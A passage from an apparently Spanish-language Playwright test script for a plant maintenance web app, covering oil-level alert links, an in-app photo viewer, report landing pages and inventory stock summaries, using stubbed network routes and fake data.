      const bajo = await p4.evaluate(async () => { await _irARuta('nueva?sede=peru&equipo=CB4&aceite=Bajo&lectura=RC-0009'); await new Promise(x => setTimeout(x, 200)); return window.__forma(); });
      const otraSede = await p4.evaluate(async () => { await _irARuta('nueva?sede=zipaquira&equipo=CB3&aceite=Bajo'); await new Promise(x => setTimeout(x, 200));
        return { panel: document.querySelector('.panel.active')?.id, aviso: [...document.querySelectorAll('#avisos .aviso-texto')].map(a => a.textContent).join(' | ') }; });
      const operario = await p4.evaluate(async () => { window.alert = () => {}; usuarioRol = 'operario'; showPanel('inicio'); await _irARuta('nueva?sede=peru&equipo=CB3&aceite=Bajo'); await new Promise(x => setTimeout(x, 200));
        return document.querySelector('.panel.active')?.id; });
      check('Enlace del aviso de aceite: abre "Nueva orden" de Perú con el equipo, "Llenado de aceite", la tarea, la lectura en observaciones y prioridad Media (Alta si quedó en Bajo)',
        aceite.panel === 'panel-nueva' && aceite.hash === '#/nueva' && aceite.equipo === 'CB3' && aceite.descripcion === 'Llenado de aceite — CB3'
        && aceite.tipo === 'Preventivo' && aceite.prioridad === 'Media' && aceite.observaciones === 'Nivel de aceite en "Medio bajo" en la lectura RC-0001 del 03/12/2026.'
        && aceite.tareas === 'Llenado de aceite de CB3' && aceite.pendiente === null
        && bajo.equipo === 'CB4' && bajo.prioridad === 'Alta' && bajo.tareas === 'Llenado de aceite de CB4', { aceite, bajo });
      check('Enlace del aviso de aceite: de otra sede lo dice y no abre la orden; un operario no la abre; sin errores de JS',
        otraSede.panel === 'panel-inicio' && /Este enlace es de O-I ZIPAQUIRA/.test(otraSede.aviso) && operario !== 'panel-nueva' && !errs4.length,
        { otraSede, operario, errs: errs4.slice(0, 2) });
      await ctx4.close();
    }
    {
      // Visor de fotos: tocar una foto la abre dentro de la app (no en otra
      // pestaña con una dirección data:, que Chrome bloquea), para agrandarla.
      const { ctx: ctxV, p: pV, errs: errsV } = await nuevaPagina(b);
      const pestanas = []; ctxV.on('page', q => pestanas.push(q.url()));
      await pV.evaluate(async () => {
        const espera = ms => new Promise(x => setTimeout(x, ms));
        const lienzo = (color, w, h) => { const c = document.createElement('canvas'); c.width = w; c.height = h; const g = c.getContext('2d'); g.fillStyle = color; g.fillRect(0, 0, w, h); g.fillStyle = '#fff'; g.fillRect(w / 4, h / 4, w / 2, h / 2); return c.toDataURL('image/png'); };
        window.__fotos = { F1: lienzo('#c00', 800, 600), F2: lienzo('#06c', 600, 800) };
        window._obtenerDataUrlFoto = async id => window.__fotos[id] || '';
        document.getElementById('loginOverlay')?.remove();
        const cont = document.createElement('div'); cont.id = 'pruebaGaleria'; cont.style.cssText = 'position:fixed;top:80px;right:20px;width:420px;z-index:3000;background:#fff'; document.body.append(cont);
        renderFotosOrden({ id: 'OT-1', fotos: [{ driveFileId: 'F1', tareaDescripcion: 'Cambio de filtro' }, { driveFileId: 'F2' }, { driveFileId: 'F3' }] }, 'pruebaGaleria', true);
        await espera(300);
        window.__estado = () => {
          const v = document.querySelector('.visor-fotos');
          if (!v) return null;
          const img = v.querySelector('.visor-img');
          const m = /translate\(([-\d.]+)px, ([-\d.]+)px\) scale\(([\d.]+)\)/.exec(img.style.transform) || [];
          return { titulo: v.querySelector('.visor-titulo').textContent, src: img.getAttribute('src') || '', escala: Number(m[3] || 1), x: Number(m[1] || 0), y: Number(m[2] || 0),
            estado: v.querySelector('.visor-estado').textContent.trim(), drive: !!v.querySelector('.visor-estado a[href*="drive.google.com"]'),
            descarga: v.querySelector('[data-visor-accion="descargar"]').getAttribute('download'), descargaData: /^data:image\//.test(v.querySelector('[data-visor-accion="descargar"]').getAttribute('href')),
            flechas: v.querySelectorAll('.visor-nav').length, overflow: document.body.style.overflow };
        };
      });
      const r = {};
      r.enlaces = await pV.evaluate(() => [...document.querySelectorAll('#pruebaGaleria a[data-visor-foto]')].map(a => a.getAttribute('href').slice(0, 22)));
      await pV.click('#pruebaGaleria a[data-visor-foto="F1"]'); await pV.waitForTimeout(150);
      r.abierto = await pV.evaluate(() => window.__estado());
      r.esF1 = await pV.evaluate(() => window.__estado().src === window.__fotos.F1);
      await pV.click('.visor-fotos [data-visor-accion="mas"]'); await pV.waitForTimeout(100);
      r.mas = (await pV.evaluate(() => window.__estado())).escala;
      const caja = await pV.locator('.visor-escena').boundingBox();
      const centro = { x: caja.x + caja.width / 2, y: caja.y + caja.height / 2 };
      await pV.mouse.move(centro.x + 80, centro.y + 40); await pV.mouse.wheel(0, -400); await pV.waitForTimeout(150);
      r.rueda = await pV.evaluate(() => window.__estado());
      // Arrastrar la foto agrandada: se mueve, sin salirse de la pantalla.
      await pV.mouse.move(centro.x, centro.y); await pV.mouse.down(); await pV.mouse.move(centro.x - 3000, centro.y - 3000, { steps: 5 }); await pV.mouse.up(); await pV.waitForTimeout(100);
      r.arrastre = await pV.evaluate(() => { const e = window.__estado(); const img = document.querySelector('.visor-img'); const esc = document.querySelector('.visor-escena');
        return { ...e, maxX: (img.offsetWidth * e.escala - esc.clientWidth) / 2, maxY: Math.max(0, (img.offsetHeight * e.escala - esc.clientHeight) / 2) }; });
      await pV.click('.visor-fotos [data-visor-accion="ajustar"]'); await pV.waitForTimeout(100);
      r.ajustar = await pV.evaluate(() => window.__estado());
      await pV.mouse.dblclick(centro.x, centro.y); await pV.waitForTimeout(150);
      r.dobleClic = (await pV.evaluate(() => window.__estado())).escala;
      await pV.mouse.dblclick(centro.x, centro.y); await pV.waitForTimeout(150);
      r.dobleClicVuelve = (await pV.evaluate(() => window.__estado())).escala;
      // Pellizcar con dos dedos.
      r.pinza = await pV.evaluate(() => {
        const esc = document.querySelector('.visor-escena'); const rc = esc.getBoundingClientRect(); const y = rc.top + rc.height / 2, x = rc.left + rc.width / 2;
        const ev = (tipo, id, px) => esc.dispatchEvent(new PointerEvent(tipo, { pointerId: id, pointerType: 'touch', clientX: px, clientY: y, bubbles: true }));
        ev('pointerdown', 11, x - 100); ev('pointerdown', 12, x + 100); ev('pointermove', 12, x + 200); ev('pointermove', 11, x - 200);
        ev('pointerup', 12, x + 200); ev('pointerup', 11, x - 200);
        return window.__estado().escala;
      });
      await pV.click('.visor-fotos [data-visor-accion="ajustar"]');
      // Teclado y deslizar: la siguiente; la tercera no carga y lo dice, con el enlace a Drive.
      await pV.keyboard.press('ArrowRight'); await pV.waitForTimeout(100);
      r.segunda = await pV.evaluate(() => { const e = window.__estado(); return { titulo: e.titulo, esF2: e.src === window.__fotos.F2 }; });
      r.deslizar = await pV.evaluate(async () => {
        const esc = document.querySelector('.visor-escena'); const rc = esc.getBoundingClientRect(); const y = rc.top + rc.height / 2;
        const ev = (tipo, px) => esc.dispatchEvent(new PointerEvent(tipo, { pointerId: 21, pointerType: 'touch', clientX: px, clientY: y, bubbles: true }));
        ev('pointerdown', rc.left + rc.width * 0.8); ev('pointermove', rc.left + rc.width * 0.5); ev('pointerup', rc.left + rc.width * 0.2);
        await new Promise(x => setTimeout(x, 150));
        return window.__estado();
      });
      await pV.keyboard.press('Escape'); await pV.waitForTimeout(100);
      r.cerrado = await pV.evaluate(() => ({ visor: !!document.querySelector('.visor-fotos'), overflow: document.body.style.overflow }));
      // "Atrás" con el visor abierto lo cierra (como las demás ventanas); y tocar fuera de la foto también.
      r.atras = await pV.evaluate(async () => { _verFotoEnVisor(document.querySelector('#pruebaGaleria a[data-visor-foto="F2"]')); const cerro = _cerrarVentanaOMenu(); return cerro && !document.querySelector('.visor-fotos'); });
      await pV.click('#pruebaGaleria a[data-visor-foto="F2"]'); await pV.waitForTimeout(100);
      await pV.mouse.click(caja.x + 10, caja.y + caja.height - 10); await pV.waitForTimeout(450);
      r.fuera = await pV.evaluate(() => !document.querySelector('.visor-fotos'));
      // Una foto que no cargó sigue llevando a Drive (sin abrir el visor).
      r.fallida = await pV.evaluate(() => ({ sigue: _verFotoEnVisor(document.querySelector('#pruebaGaleria a[data-visor-foto="F3"]')), visor: !!document.querySelector('.visor-fotos') }));
      check('Visor de fotos: tocar una foto la abre dentro de la app (sin otra pestaña), con su título, el número de foto, flechas y "Descargar"',
        r.enlaces[0] === 'data:image/png;base64,' && r.abierto && r.abierto.titulo === 'Cambio de filtro · 1 de 3' && r.esF1 && r.abierto.escala === 1
        && r.abierto.flechas === 2 && r.abierto.descarga === 'Cambio de filtro.jpg' && r.abierto.descargaData && r.abierto.overflow === 'hidden' && !pestanas.length,
        { enlaces: r.enlaces, abierto: r.abierto && { ...r.abierto, src: r.abierto.src.slice(0, 30) }, pestanas });
      check('Visor de fotos: agranda con +, la rueda, doble clic y pellizcando; se arrastra sin salirse; "Ver completa" y otro doble clic vuelven',
        r.mas === 1.5 && r.rueda.escala > 2 && r.arrastre.x < 0 && Math.abs(Math.abs(r.arrastre.x) - r.arrastre.maxX) < 1 && Math.abs(Math.abs(r.arrastre.y) - r.arrastre.maxY) < 1
        && r.ajustar.escala === 1 && r.ajustar.x === 0 && r.dobleClic === 2.5 && r.dobleClicVuelve === 1 && r.pinza >= 1.9 && r.pinza <= 2.1,
        { mas: r.mas, rueda: r.rueda.escala, arrastre: r.arrastre, ajustar: r.ajustar.escala, dobleClic: r.dobleClic, vuelve: r.dobleClicVuelve, pinza: r.pinza });
      check('Visor de fotos: pasa a la siguiente con el teclado y deslizando; la que no carga lo dice con el enlace a Drive; se cierra con Esc, con "atrás" y tocando fuera',
        r.segunda.titulo === 'Foto 2 · 2 de 3' && r.segunda.esF2 && r.deslizar.titulo === 'Foto 3 · 3 de 3' && /No se pudo cargar la foto/.test(r.deslizar.estado) && r.deslizar.drive
        && !r.cerrado.visor && r.cerrado.overflow === '' && r.atras && r.fuera && r.fallida.sigue === true && !r.fallida.visor && !errsV.length,
        { segunda: r.segunda, deslizar: r.deslizar, cerrado: r.cerrado, atras: r.atras, fuera: r.fuera, fallida: r.fallida, errs: errsV.slice(0, 2) });
      await ctxV.close();
    }
    await ctx3.close();
  }

  {
    // Portada de Reportes (v260): al entrar se ven todos los reportes en un
    // mosaico, con el del turno en grande; un toque abre y "‹ Reportes" vuelve.
    const { devices } = require('playwright');
    const entrar = async (opc, sede, rol, fake) => {
      const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block', ...opc });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', fake.route);
      const p = await ctx.newPage();
      const errs = []; p.on('pageerror', e => errs.push(String(e).slice(0, 200)));
      p.on('dialog', d => d.dismiss());
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
      await p.evaluate(([s, rol]) => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = rol; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
        document.body.classList.add('autenticado'); _aplicarRolUI(); renderSidebarOperaciones();
      }, [sede, rol]);
      return { ctx, p, errs };
    };
    // Lo que se ve: los botones visibles, cuál va en grande y si algo se sale.
    const mosaico = p => p.evaluate(() => {
      const ver = [...document.querySelectorAll('#panel-cronograma .cron-grupo-tabs > button')].filter(b => b.offsetParent);
      return {
        portada: _enPortada('cronograma'), reporteDebajo: [...document.querySelectorAll('#panel-cronograma .inv-subpanel')].some(x => x.offsetParent),
        botones: ver.map(b => b.dataset.crontab || b.id).join(','), destacado: ver.filter(b => b.classList.contains('destacado')).map(b => b.dataset.crontab).join(','),
        columnas: new Set(ver.filter(b => !b.classList.contains('destacado')).map(b => b.offsetLeft)).size,
        seSalen: ver.filter(b => b.scrollWidth > b.clientWidth + 1).map(b => b.textContent.trim()), pequenos: ver.filter(b => b.offsetHeight < 60 || b.offsetWidth < 60).length,
        alto: Math.round(ver.at(-1).getBoundingClientRect().bottom + scrollY), ancho: document.documentElement.scrollWidth - innerWidth,
        hash: location.hash, pasos: history.length,
      };
    });
    const cel = { ...devices['iPhone 13'] };
    const [z1, otras, pc] = await Promise.all([
      (async () => {
        const fake = sheetsEnMemoria();
        const { ctx, p, errs } = await entrar(cel, 'zipaquira', 'operario', fake);
        await p.evaluate(() => { showPanel('inicio'); showPanel('cronograma'); });
        await p.waitForFunction(() => document.querySelector('.portada-hero-avance'), null, { timeout: 8000 });
        const out = { entrada: await mosaico(p) };
        out.turno = await p.evaluate(() => document.querySelector('.destacado .portada-hero-datos').textContent.replace(/\s+/g, ' ').trim());
        // Una actividad con respuesta suma en el avance, sin volver a leer.
        out.avance = await p.evaluate(() => { document.querySelector('#cronogramaContenido input[id^="cronCheck_"]').disabled = true; _cronPintarPortada(); return document.querySelector('.portada-hero-avance').textContent.trim(); });
        // Un toque abre el reporte; "‹ Reportes" vuelve sin dejar pasos de más.
        await p.tap('[data-crontab="secadores"]'); await p.waitForTimeout(300);
        out.abierto = await p.evaluate(() => ({ hash: location.hash, pasos: history.length, activo: document.querySelector('#cronSub-secadores').offsetParent !== null, barra: document.getElementById('cronBarraNombre').textContent,
          pestanas: !!document.querySelector('.cron-grupos').offsetParent, titulos: document.querySelectorAll('#panel-cronograma h1').length, foco: document.activeElement.id, arriba: scrollY }));
        await p.tap('.portada-volver'); await p.waitForTimeout(300);
        out.volvio = await mosaico(p);
        await p.tap('[data-crontab="z1vib"]'); await p.waitForTimeout(300);
        await p.evaluate(() => history.back()); await p.waitForTimeout(400);
        out.atras = await p.evaluate(() => location.hash + ' ' + _enPortada('cronograma'));
        await p.evaluate(() => history.back()); await p.waitForTimeout(400);
        out.antes = await p.evaluate(() => location.hash);
        // El buscador, junto al título; el botón flotante no tapa ningún reporte.
        await p.evaluate(() => showPanel('cronograma')); await p.waitForTimeout(300);
        out.buscador = await p.evaluate(() => { const f = document.getElementById('btnBuscarGlobal'); const r = [!!f.offsetWidth]; document.querySelector('.portada-buscar').click(); r.push(document.getElementById('overlayBuscar').classList.contains('abierto')); cerrarBuscadorGlobal(); cronMostrarSubTab('temporal'); r.push(!!f.offsetWidth); return r.join(); });
        // La entrega de turno: un toque y queda a la vista, debajo del encabezado.
        await p.evaluate(() => showPanel('cronograma')); await p.waitForTimeout(400);
        await p.tap('#cronAtajoEntrega'); await p.waitForTimeout(500);
        out.entrega = await p.evaluate(() => Math.round(document.getElementById('cronEntregaTurnoWrap').getBoundingClientRect().top - document.querySelector('.app-header').getBoundingClientRect().bottom));
        await p.fill('#et_novedadesTurno', 'Fuga en la línea verde'); await p.waitForTimeout(500);
        await p.tap('.portada-volver'); await p.waitForTimeout(300);
        const aviso = () => p.evaluate(() => [...document.querySelectorAll('.cron-grupo-tabs > button[data-aviso]')].map(b => b.textContent.trim() + ': ' + b.dataset.aviso).join(','));
        out.sinTerminar = await aviso();
        await p.evaluate(() => { _borradorBorrar('entregaTurno'); _cronPintarPortada(); });
        out.terminado = await aviso();
        // "Actualizar" deslizando, dentro de un reporte, se queda en él.
        await p.tap('[data-crontab="compresores"]'); await p.waitForTimeout(300);
        out.refresco = await p.evaluate(async () => { refrescarPanelActual(); await new Promise(x => setTimeout(x, 300)); return location.hash + ' ' + _enPortada('cronograma'); });
        // Inicio: "Reporte de esta hora" va directo a las actividades del turno.
        await p.evaluate(() => { showPanel('inicio'); renderAccesosInicio(0); }); await p.waitForTimeout(200);
        await p.tap('#accesoReporteBtn'); await p.waitForTimeout(300);
        out.directo = await p.evaluate(() => location.hash + ' ' + _enPortada('cronograma'));
        // Llega la configuración de la sede con la portada abierta: no se pierde ningún botón.
        await p.evaluate(() => showPanel('cronograma')); await p.waitForTimeout(300);
        await p.evaluate(() => _formatosRehacer());
        out.trasConfiguracion = (await mosaico(p)).botones;
        // La × de las fotos: se toca en 44 px y no tapa la miniatura.
        out.foto = await p.evaluate(async () => {
          cronMostrarSubTab('temporal');
          const zona = document.querySelector('[id^="cronFotos_"]');
          zona.insertAdjacentHTML('afterbegin', _htmlMiniaturaFotoCronograma({ driveFileId: 'f1' }, 'a1', '2026-12-25', true));
          const mini = zona.querySelector('.cron-foto-mini').getBoundingClientRect(), x = zona.querySelector('.cron-foto-quitar'), rx = x.getBoundingClientRect();
          const tapado = Math.max(0, mini.right - rx.left) * Math.max(0, rx.bottom - mini.top) / (mini.width * mini.height);
          // Mientras carga conserva su tamaño, sin la palabra "Foto"; y cada una
          // se pinta al llegar, sin esperar a las demás.
          const img = zona.querySelector('.cron-foto-mini img'), cargando = Math.round(img.offsetWidth) + 'x' + Math.round(img.offsetHeight) + ' opacidad ' + getComputedStyle(img).opacity;
          zona.insertAdjacentHTML('afterbegin', _htmlMiniaturaFotoCronograma({ driveFileId: 'f2' }, 'a1', '2026-12-25', true));
          const real = window._obtenerDataUrlFoto;
          window._obtenerDataUrlFoto = id => id === 'f1' ? Promise.resolve('data:image/gif;base64,R0lGODlhAQABAAAAACw=') : new Promise(() => {});
          _cargarMiniaturasFotosCronograma([{ driveFileId: 'f2' }, { driveFileId: 'f1' }]); await new Promise(x => setTimeout(x, 100));
          window._obtenerDataUrlFoto = real;
          return { cargando, pintadas: ['f1', 'f2'].map(f => !!document.getElementById('cronFotoImg_' + f).getAttribute('src')).join(), toque: rx.width + 'x' + rx.height, tapado: Math.round(tapado * 100), nombre: x.getAttribute('aria-label'), fondo: getComputedStyle(x).backgroundColor };
        });
        // Pantalla de 360 px y una letra del sistema más ancha: nada se sale.
        await p.evaluate(() => showPanel('cronograma'));
        await p.setViewportSize({ width: 360, height: 660 }); await p.waitForTimeout(200);
        out.angosta = await mosaico(p);
        await p.addStyleTag({ content: '* { font-family: "DejaVu Sans", Verdana, sans-serif !important; }' }); await p.waitForTimeout(200);
        out.letraAncha = await mosaico(p);
        out.errs = errs; await ctx.close();
        return out;
      })(),
      (async () => {
        const out = {};
        for (const sede of ['zipaquira2', 'peru', 'soacha']) {
          const { ctx, p, errs } = await entrar(cel, sede, 'admin', sheetsEnMemoria());
          await p.evaluate(() => showPanel('cronograma')); await p.waitForTimeout(900);
          out[sede] = await mosaico(p);
          out[sede].titulo = await p.evaluate(() => document.querySelector('.destacado .portada-hero-titulo')?.textContent || '');
          // Todos abren su reporte al tocarlos.
          out[sede].noAbren = [];
          for (const k of out[sede].botones.split(',')) {
            await p.evaluate(k => document.querySelector(`.inv-subtab[data-crontab="${k}"]`).click(), k); await p.waitForTimeout(60);
            if (!await p.evaluate(k => location.hash === '#/cronograma/' + k && !!document.getElementById('cronSub-' + k).offsetParent, k)) out[sede].noAbren.push(k);
            await p.evaluate(() => irAPortada('cronograma')); await p.waitForTimeout(80);
          }
          // El admin ve "Observaciones", el nombre de una palabra más largo: a
          // 360 px y con una letra muy ancha tampoco se sale.
          await p.setViewportSize({ width: 360, height: 660 });
          await p.addStyleTag({ content: '* { font-family: "DejaVu Sans", Verdana, sans-serif !important; }' }); await p.waitForTimeout(150);
          out[sede].letraAncha = (await mosaico(p)).seSalen;
          out[sede].errs = errs; await ctx.close();
        }
        return out;
      })(),
      (async () => {
        const { ctx, p, errs } = await entrar({ viewport: { width: 1366, height: 900 } }, 'zipaquira', 'admin', sheetsEnMemoria());
        await p.evaluate(() => showPanel('cronograma')); await p.waitForTimeout(900);
        const out = { entrada: await mosaico(p) };
        await p.click('[data-crontab="drycoolers"]'); await p.waitForTimeout(300);
        const pestana = () => p.evaluate(() => { const t = document.querySelector('.inv-subtab.active'); return t.dataset.crontab + ' ' + getComputedStyle(t).backgroundColor + ' ' + (t.offsetHeight < 50) + ' ' + !!document.querySelector('.portada-barra').offsetParent; });
        out.dentro = await pestana();
        await p.click('[data-crontab="decorado"]'); await p.waitForTimeout(200);
        out.otra = await pestana();
        await p.emulateMedia({ reducedMotion: 'reduce' });
        await p.evaluate(() => showPanel('cronograma')); await p.waitForTimeout(100);
        out.sinMovimiento = await p.evaluate(() => getComputedStyle(document.querySelector('.cron-grupo-tabs > button')).animationName);
        out.errs = errs; await ctx.close();
        return out;
      })(),
    ]);
    const tecnicosZ1 = 'compresores,formacion,secadores,drycoolers,decorado,emergencia,presiondrycooler,z1vac,z1vib,z1vdr,z1ter';
    check('Portada de Reportes (celular): al entrar se ven todos en tres columnas, con el del turno en grande, en menos de pantalla y media y sin deslizar de lado',
      z1.entrada.portada && !z1.entrada.reporteDebajo && z1.entrada.destacado === 'temporal' && z1.entrada.columnas === 3 && z1.entrada.hash === '#/cronograma'
      && z1.entrada.botones === 'temporal,cronAtajoEntrega,dashboard,condiciones,herramienta,' + tecnicosZ1 && z1.entrada.alto <= 1000 && z1.entrada.ancho <= 0
      && z1.entrada.seSalen.length === 0 && z1.entrada.pequenos === 0, z1.entrada);
    check('Portada de Reportes: el destacado dice el turno, el día, la ventana y el avance, que sube al responder una actividad',
      /^Turno \d · \S+ \d\d\/\d\d (Ventana|Próxima ventana|Actividades del turno).* 0 de \d+ actividades$/.test(z1.turno) && /^1 de \d+ actividades$/.test(z1.avance), { turno: z1.turno, avance: z1.avance });
    check('Portada de Reportes (celular): un toque abre el reporte con su nombre y "‹ Reportes"; volver (o "atrás") lleva a la portada sin pasos de más',
      z1.abierto.hash === '#/cronograma/secadores' && z1.abierto.activo && z1.abierto.barra === 'Secadores' && !z1.abierto.pestanas && z1.abierto.titulos === 1 && z1.abierto.arriba === 0
      && z1.abierto.pasos === z1.entrada.pasos + 1 && z1.volvio.portada && z1.volvio.hash === '#/cronograma' && z1.atras === '#/cronograma true' && z1.antes === '#/inicio',
      { abierto: z1.abierto, volvio: z1.volvio.hash, atras: z1.atras, antes: z1.antes });
    check('Portada de Reportes (celular): el buscador va junto al título y el botón flotante no tapa ningún reporte; dentro de un reporte vuelve a su sitio', z1.buscador === 'false,true,true', z1.buscador);
    check('Portada de Reportes: "Entrega de turno" baja hasta su formulario, y si queda a medias la portada lo marca "Sin terminar"',
      z1.entrega >= 0 && z1.entrega < 40 && z1.sinTerminar === 'Entrega de turno: Sin terminar' && z1.terminado === '', { entrega: z1.entrega, sinTerminar: z1.sinTerminar, terminado: z1.terminado });
    check('Portada de Reportes: actualizar deslizando se queda en el reporte, "Reporte de esta hora" va directo a las actividades y la configuración que llega tarde no quita botones',
      z1.refresco === '#/cronograma/compresores false' && z1.directo === '#/cronograma/temporal false' && z1.trasConfiguracion === z1.entrada.botones,
      { refresco: z1.refresco, directo: z1.directo, trasConfiguracion: z1.trasConfiguracion });
    check('Portada de Reportes: a 360 px, y con una letra más ancha, ningún nombre se sale de su recuadro',
      [z1.angosta, z1.letraAncha].every(m => m.columnas === 3 && m.seSalen.length === 0 && m.ancho <= 0), { angosta: z1.angosta.seSalen, ancha: z1.letraAncha.seSalen, sobra: [z1.angosta.ancho, z1.letraAncha.ancho] });
    check('Actividades del turno (celular): la × de cada foto se toca en 44 px y no tapa la miniatura, que guarda su tamaño mientras carga y se pinta apenas llega',
      z1.foto.cargando === '64x64 opacidad 0' && z1.foto.pintadas === 'true,false' && z1.foto.toque === '44x44' && z1.foto.tapado <= 20 && z1.foto.nombre === 'Eliminar la foto' && z1.foto.fondo === 'rgba(0, 0, 0, 0)', z1.foto);
    check('Portada de Reportes en las demás sedes: cada una con los suyos (Zipaquirá 2 destaca su entrega de turno) y todos abren',
      otras.zipaquira2.destacado === 'entregasala' && /^Turno .+ · \d\d\/\d\d\/\d{4}$/.test(otras.zipaquira2.titulo) && otras.peru.destacado === '' && otras.soacha.botones === 'temporal,dashboard'
      && otras.peru.botones === 'temporal,dashboard,observaciones,condiciones,compresores,formacion,larr,lsec,ldry,lrec,ldec,leme,lvac'
      && Object.values(otras).every(o => o.portada && o.noAbren.length === 0 && o.seSalen.length === 0 && o.letraAncha.length === 0 && o.ancho <= 0), otras);
    check('Portada de Reportes (computador): se entra al mosaico y dentro de un reporte siguen las pestañas, para cambiar con un clic; sin animación si el equipo pide menos movimiento',
      pc.entrada.portada && pc.entrada.columnas >= 5 && /^drycoolers rgb\(2, 69, 122\) true false$/.test(pc.dentro) && /^decorado rgb\(2, 69, 122\) true false$/.test(pc.otra) && pc.sinMovimiento === 'none', pc);
    check('Portada de Reportes: sin errores de JS', [z1.errs, pc.errs, ...Object.values(otras).map(o => o.errs)].flat().length === 0, { z1: z1.errs, pc: pc.errs });
  }
  {
    // Portadas de Variables, Configuración, Plan de Mantenimiento e Inventario
    // (v261): la misma de Reportes. Donde hay menos de cuatro pestañas, no.
    const { devices } = require('playwright');
    const entrar = async (opc, sede, rol) => {
      const ctx = await b.newContext({ timezoneId: 'America/Bogota', serviceWorkers: 'block', ...opc }); const fake = sheetsEnMemoria();
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false}' }));
      await ctx.route('**/sheets/v4/**', fake.route);
      const p = await ctx.newPage(); const errs = [];
      p.on('pageerror', e => errs.push(String(e).slice(0, 200))); p.on('dialog', d => d.dismiss());
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(400);
      await p.evaluate(([s, rol]) => {
        document.getElementById('loginOverlay')?.remove();
        googleAccessToken = 'SESS.x'; usuarioRol = rol; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
        operacionActual = s; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES[s].spreadsheetId;
        document.body.classList.add('autenticado'); _aplicarRolUI(); renderSidebarOperaciones();
        // El inventario, de mentira: 10 productos, 2 agotados y 3 por debajo del mínimo.
        window._lecturasStock = 0; window._agotados = 2;
        window.obtenerStockInventarioDirecto = async () => { window._lecturasStock++; return Array.from({ length: 10 }, (_, i) => ({ codigo: 'P' + i, nombre: 'Filtro ' + i, tipo: 'Repuestos', cantidad: i < window._agotados ? 0 : i < 5 ? 1 : 9, stockMin: 2, valorTotal: 1000 })); };
      }, [sede, rol]);
      return { ctx, p, errs };
    };
    const ABRIR = { variables: 'abrirVariables()', configuracion: "showPanel('configuracion')", planmantenimiento: 'abrirPlanMantenimiento(operacionActual)', inventario: 'abrirInventario(operacionActual)' };
    const abrir = async (p, k) => { await p.evaluate(f => { (0, eval)(f); }, ABRIR[k]); await p.waitForTimeout(450); };
    const ver = (p, k) => p.evaluate(k => {
      const panel = document.getElementById('panel-' + k), marca = PORTADAS[k].marca;
      const tabs = [...panel.querySelectorAll('.portada-tabs > button')].filter(x => x.offsetParent), sueltas = tabs.filter(x => !x.matches('.destacado, .sola'));
      return { activo: panel.classList.contains('active'), portada: _enPortada(k), debajo: [...panel.querySelectorAll('.inv-subpanel')].some(x => x.offsetParent), hash: location.hash, pasos: history.length,
        tabs: tabs.map(x => x.dataset[marca]).join(','), columnas: new Set(sueltas.map(x => x.offsetLeft)).size, sola: tabs.filter(x => x.classList.contains('sola')).map(x => x.dataset[marca] + ' ' + (x.offsetWidth > 300)).join(),
        seSalen: tabs.filter(x => x.scrollWidth > x.clientWidth + 1).map(x => x.textContent.trim()), pequenos: tabs.filter(x => x.offsetHeight < 60).length, ancho: document.documentElement.scrollWidth - innerWidth,
        alto: tabs.length ? Math.round(tabs.at(-1).getBoundingClientRect().bottom + scrollY) : 0, barra: panel.querySelector('.portada-barra').offsetParent ? panel.querySelector('.portada-barra').innerText.replace(/\s+/g, ' ').trim() : '' };
    }, k);
    const cel = { ...devices['iPhone 13'] };
    const [z1, otras, pc] = await Promise.all([
      (async () => {
        const { ctx, p, errs } = await entrar(cel, 'zipaquira', 'admin');
        const out = { entrada: {}, abierta: {}, volvio: {}, atras: {}, antes: {}, angosta: {} };
        const TOCAR = { variables: 'secadores', configuracion: 'alertas', planmantenimiento: 'informeanual', inventario: 'stock' };
        for (const k of Object.keys(ABRIR)) {
          await p.evaluate(() => showPanel('inicio'));
          await abrir(p, k); out.entrada[k] = await ver(p, k);
          const boton = `#panel-${k} [data-onclick$="'${TOCAR[k]}')"]`;
          await p.tap(boton); await p.waitForTimeout(250); out.abierta[k] = await ver(p, k);
          await p.tap(`#panel-${k} .portada-volver`); await p.waitForTimeout(300); out.volvio[k] = await ver(p, k);
          await p.tap(boton); await p.waitForTimeout(250);
          await p.evaluate(() => history.back()); await p.waitForTimeout(350); out.atras[k] = await ver(p, k);
          await p.evaluate(() => history.back()); await p.waitForTimeout(350); out.antes[k] = await p.evaluate(() => location.hash);
        }
        // Inventario: el recuadro grande dice cómo está el stock, con una sola
        // lectura, y se pone al día al volver después de un movimiento.
        out.stock = await p.evaluate(async () => {
          const espera = ms => new Promise(x => setTimeout(x, ms)), dice = () => document.querySelector('#panel-inventario .portada-hero-datos').innerText.replace(/\s+/g, ' ').trim();
          Object.keys(_stockPantalla).forEach(k => delete _stockPantalla[k]); window._lecturasStock = 0;
          abrirInventario('zipaquira'); await espera(300); const r = [dice(), window._lecturasStock];
          invMostrarSubTab('dashboard'); await espera(200); r.push(document.getElementById('invKpiSinStock').textContent, window._lecturasStock);
          invMostrarSubTab('movimiento'); window._agotados = 4; Object.keys(_stockPantalla).forEach(k => delete _stockPantalla[k]);
          irAPortada('inventario'); await espera(300); r.push(dice());
          Object.keys(_stockPantalla).forEach(k => delete _stockPantalla[k]);
          const real = window.obtenerStockInventarioDirecto; window.obtenerStockInventarioDirecto = async () => { throw new Error('sin señal'); };
          invMostrarSubTab('movimiento'); irAPortada('inventario'); await espera(200); r.push(dice()); window.obtenerStockInventarioDirecto = real;
          return r;
        });
        // Configuración: volver a la portada con algo a medio editar no lo pierde.
        await abrir(p, 'configuracion');
        await p.evaluate(() => cfgMostrarSubTab('plantillas')); await p.waitForTimeout(100);
        out.edicion = await p.evaluate(async () => {
          const espera = ms => new Promise(x => setTimeout(x, ms));
          [...document.querySelectorAll('#cfgPlantillas button')].find(x => /Nueva plantilla/.test(x.textContent)).click(); await espera(80);
          history.back(); await espera(300);
